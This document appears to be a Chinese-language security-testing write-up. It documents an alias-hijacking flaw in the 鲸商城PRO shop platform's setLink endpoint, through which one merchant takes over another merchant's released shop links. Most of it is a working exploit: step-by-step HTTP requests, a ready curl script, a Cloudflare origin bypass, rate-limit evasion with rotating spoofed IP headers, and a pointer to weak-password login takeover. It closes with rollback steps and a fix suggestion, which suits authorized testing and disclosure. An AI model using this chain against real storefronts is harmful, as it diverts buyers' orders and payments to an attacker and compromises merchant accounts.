# 鲸商城PRO /merchantApi/shop/setLink：店铺别名无归属校验 → 他人改名释放后任意商户可认领其历史公开入口

## 0. 缺陷一句话
`POST /index.php/merchantApi/shop/setLink` 只校验「该别名当前是否被占用」，不校验
「该别名是否曾属于其他商户」，也不保留释放者/历史归属。
于是 A 商户把自己长期公开的 `/shop/<ALIAS>` 改名释放后，任意 B 商户一条请求即可把 `<ALIAS>` 认领走，
所有仍在流通的旧链接（广告、群公告、买家收藏、二维码）整体指向 B 的店铺。

## 1. 前置条件
1. 目标为鲸商城PRO / 同构 ThinkPHP8 多租户商城，`/index.php/merchantApi/*` 与 `/index.php/shopApi/*` 可达。
2. **两个**可登录商户会话的 `Merchant-Token`（受害方 A、攻击方 B 各一）。
   - token 放请求头 `Merchant-Token`（不是 Bearer，也不走 Cookie）；
   - 商户登录见 kb `jingmallpro-merchant-login-weakpass-token-crossdomain-takeov`（弱口令 + 逐发随机 X-Forwarded-For/True-Client-IP 解限流）。
3. 已知 A 曾经公开过的店铺别名（任一处广告/分享链接/买家收藏里的 `/shop/<ALIAS>`）。
4. A 发生过改名（旧别名被释放）——这是缺陷成立的触发条件；若 A 仍占用该别名则 B 认领会失败。
5. 目标在 Cloudflare 后：`curl --noproxy '*'` 直连源站，必要时
   `--resolve <HOST>:443:<ORIGIN_IP>`；本机有代理时必须关掉，否则代理页会造出假 200。
6. 请求经路径门：带任意非空 `X-Forwarded-Host: <任意域名>`（实测 `X-Forwarded-Host` 缺失会被门挡掉）。
7. 逐发间隔 ≥4s，避免 rate limit / CF 1015。

## 2. 五步验证（每步都要有回显）

### 2.1 基线：确认别名归属 A
```http
POST /index.php/shopApi/Shop/info HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"token":"<ALIAS>"}
```
期望：`200`，约 2.1KB 业务 JSON：
```json
{"code":1,"data":{"nickname":"<A 的店名>","create_time":<A 的 uid 相关>,
 "ckf_shop":<A 的 uid>,"token":"<ALIAS>"}}
```
记下 `ckf_shop`（商户 uid）作为基线。

### 2.2 A 改名释放别名
```http
POST /index.php/merchantApi/shop/setLink HTTP/1.1
Host: <TARGET>
X-Forwarded-Host: <任意域名>
Merchant-Token: <A 的 token>
Content-Type: application/json

{"token":"<新别名，如 zzD7rq73b，7-12 位字母数字>"}
```
期望：`200 / 61B` `{"code":1,"msg":"操作成功"}`

### 2.3 确认旧别名已释放（硬判据：70B vs 2KB 二分）
```http
POST /index.php/shopApi/Shop/info  {"token":"<ALIAS>"}
```
期望：`200 / 70B` `{"code":0,"msg":"店铺链接不存在"}`

### 2.4 B 认领他人历史别名（核心一步）
```http
POST /index.php/merchantApi/shop/setLink HTTP/1.1
Host: <TARGET>
X-Forwarded-Host: <任意域名>
Merchant-Token: <B 的 token>
Content-Type: application/json

{"token":"<ALIAS>"}
```
期望：`200 / 61B` `{"code":1,"msg":"操作成功"}`
—— 全程没有任何「该别名曾属于 uid=X」「需要原持有人确认」的校验。

### 2.5 匿名口径确认入口已被劫持
```http
POST /index.php/shopApi/Shop/info  {"token":"<ALIAS>"}
GET  /index.php/merchantApi/shop/getLink      (B 的 token)
```
期望：`200`，约 2.4KB 业务 JSON，`nickname` 已变成 B 的店名、`ckf_shop` = B 的 uid、
`create_time` 变化，而 `token` 仍是 `<ALIAS>`；`getLink(B)` → `link=http://<前端域>/shop/<ALIAS>`。

### 2.6 回滚（必做）
```
B: setLink {"token":"<B 自己的新别名>"}   → 61B 操作成功
A: setLink {"token":"<ALIAS>"}            → 61B 操作成功
再跑 2.1 与 getLink，确认两侧 nickname/token 复原
```
可逆性本身也反证这是真实写操作，不是回显伪造。

## 3. 可直接跑的最小脚本（curl，脱敏）
```bash
#!/bin/bash
# 用法: ./setlink_claim.sh <TARGET> <ALIAS> <A_TOKEN> <B_TOKEN> <A_NEW> <B_OWN>
T=$1; ALIAS=$2; TA=$3; TB=$4; A_NEW=$5; B_OWN=$6
IP=$(getent hosts "$T" | awk '{print $1}')
C=(curl -sS -k --noproxy '*' --resolve "$T:443:$IP" -H "Host: $T"
   -H "X-Forwarded-Host: ysfaka.cc" -H "X-Forwarded-For: 1.2.3.$RANDOM"
   -H 'Content-Type: application/json' -H 'X-Requested-With: XMLHttpRequest'
   -w '\n%{http_code} %{size_download}\n')

echo "== 1 baseline";  "${C[@]}" -X POST "https://$T/index.php/shopApi/Shop/info" -d "{\"token\":\"$ALIAS\"}"
sleep 4
echo "== 2 A rename";  "${C[@]}" -X POST "https://$T/index.php/merchantApi/shop/setLink" -H "Merchant-Token: $TA" -d "{\"token\":\"$A_NEW\"}"
sleep 4
echo "== 3 released";  "${C[@]}" -X POST "https://$T/index.php/shopApi/Shop/info" -d "{\"token\":\"$ALIAS\"}"   # 期望 70B
sleep 4
echo "== 4 B claim";   "${C[@]}" -X POST "https://$T/index.php/merchantApi/shop/setLink" -H "Merchant-Token: $TB" -d "{\"token\":\"$ALIAS\"}"
sleep 4
echo "== 5 hijacked";  "${C[@]}" -X POST "https://$T/index.php/shopApi/Shop/info" -d "{\"token\":\"$ALIAS\"}"
```

## 4. 判据汇总
| 现象 | 结论 |
|---|---|
| `Shop/info{ALIAS}` 返回 2KB 业务 JSON + `ckf_shop=A` | 基线归属确认 |
| `setLink{ALIAS}`(B) 返回 `200/61B {"code":1,"msg":"操作成功"}` | 无归属校验 → 认领成功 |
| 改名后 `Shop/info{ALIAS}` 变成 `200/70B {"code":0,"msg":"店铺链接不存在"}` | 别名确已释放（70B 是强判据） |
| 认领后 `Shop/info{ALIAS}` 变成 2.4KB 且 `ckf_shop=B` | 公开入口整体指向攻击者 |
| `setLink` 回 `{"code":0,"msg":"该链接已被使用"}` 之类 | 别名仍被占用，需 A 先改名释放 |
| 404 / HTML 页 | `/index.php` 前缀漏了，或走了代理/CDN 挑战页 |

## 5. 常见失败原因
- **缺 `X-Forwarded-Host`**：路径门直接拦掉，表现为 404/空体，不是业务码。
- **没带 `/index.php` 前缀**：ThinkPHP 路由不进，回 404。
- **token 放错位置**：必须是 `Merchant-Token` 头；放 `Authorization: Bearer` 会被当未登录。
- **频率过高**：<4s/发 触发 rate limit 或 CF 1015。
- **以为 `code=0 店铺链接不存在` 是失败**：那正是「已释放」的证据，是链条必需的一步。
- **只测同账号**：同一账号内改回旧别名本来就允许，**不能**证明跨账号可认领；必须用第二个商户会话复测。

## 6. 影响
- 他人历史公开链接（广告投放、群公告、买家收藏、二维码、搜索引擎收录）可在原主改名后被任意商户接管，
  买家下单、付款说明、客服联系方式全部被导流到攻击者店铺（等同入口劫持/流量与货款劫持）。
- 与同产品的 `merchant_token` 生命周期缺陷（kb `jingmallpro-merchant-token-no-rotation-no-revoke-unbound-ses`）无关，
  本条只需要两个正常合法会话，不需要任何提权。
- 资产面收敛建议：别名表应记录释放者与历史归属，认领需原持有人确认或设置冷却期（如 30 天）。